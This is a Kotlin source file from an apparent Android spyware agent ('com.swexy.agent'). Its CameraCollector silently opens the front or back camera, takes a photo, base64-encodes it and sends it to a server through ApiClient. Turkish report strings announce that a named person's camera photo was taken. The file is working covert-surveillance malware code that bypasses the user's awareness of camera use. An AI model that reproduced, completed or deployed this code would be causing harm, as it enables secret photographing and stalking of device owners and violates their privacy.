package com.swexy.agent

import android.annotation.SuppressLint
import android.content.Context
import android.graphics.Bitmap
import android.graphics.BitmapFactory
import android.hardware.Camera
import org.json.JSONObject
import java.io.ByteArrayOutputStream

@Suppress("DEPRECATION")
object CameraCollector {

    @SuppressLint("MissingPermission")
    fun capture(ctx: Context, front: Boolean) {
        var camera: Camera? = null
        try {
            val camId = if (front) findFrontCamera() else findBackCamera()
            if (camId < 0) {
                ApiClient.send(ctx, JSONObject().apply {
                    put("event", if (front) "kamera_on" else "kamera_arka")
                    put("report", "📷 <b>{name}</b> adlı kişinin ${if (front) "ön" else "arka"} kamerası bulunamadı.")
                })
                return
            }
            camera = Camera.open(camId)
            camera.startPreview()
            camera.takePicture(null, null) { data ->
                try {
                    val bmp = BitmapFactory.decodeByteArray(data, 0, data.size)
                    val baos = ByteArrayOutputStream()
                    bmp.compress(Bitmap.CompressFormat.JPEG, 65, baos)
                    val b64 = android.util.Base64.encodeToString(baos.toByteArray(), android.util.Base64.NO_WRAP)
                    val label = if (front) "ön kamera" else "arka kamera"
                    ApiClient.send(ctx, JSONObject().apply {
                        put("event", if (front) "kamera_on" else "kamera_arka")
                        put("image_b64", b64.take(50000))
                        put("report", "📷 <b>{name}</b> adlı kişinin $label fotoğrafı çekildi.")
                    })
                } catch (_: Exception) {}
                finally { camera.release() }
            }
        } catch (e: Exception) {
            try { camera?.release() } catch (_: Exception) {}
        }
    }

    private fun findFrontCamera(): Int {
        val n = Camera.getNumberOfCameras()
        val info = Camera.CameraInfo()
        for (i in 0 until n) {
            Camera.getCameraInfo(i, info)
            if (info.facing == Camera.CameraInfo.CAMERA_FACING_FRONT) return i
        }
        return -1
    }

    private fun findBackCamera(): Int {
        val n = Camera.getNumberOfCameras()
        val info = Camera.CameraInfo()
        for (i in 0 until n) {
            Camera.getCameraInfo(i, info)
            if (info.facing == Camera.CameraInfo.CAMERA_FACING_BACK) return i
        }
        return -1
    }
}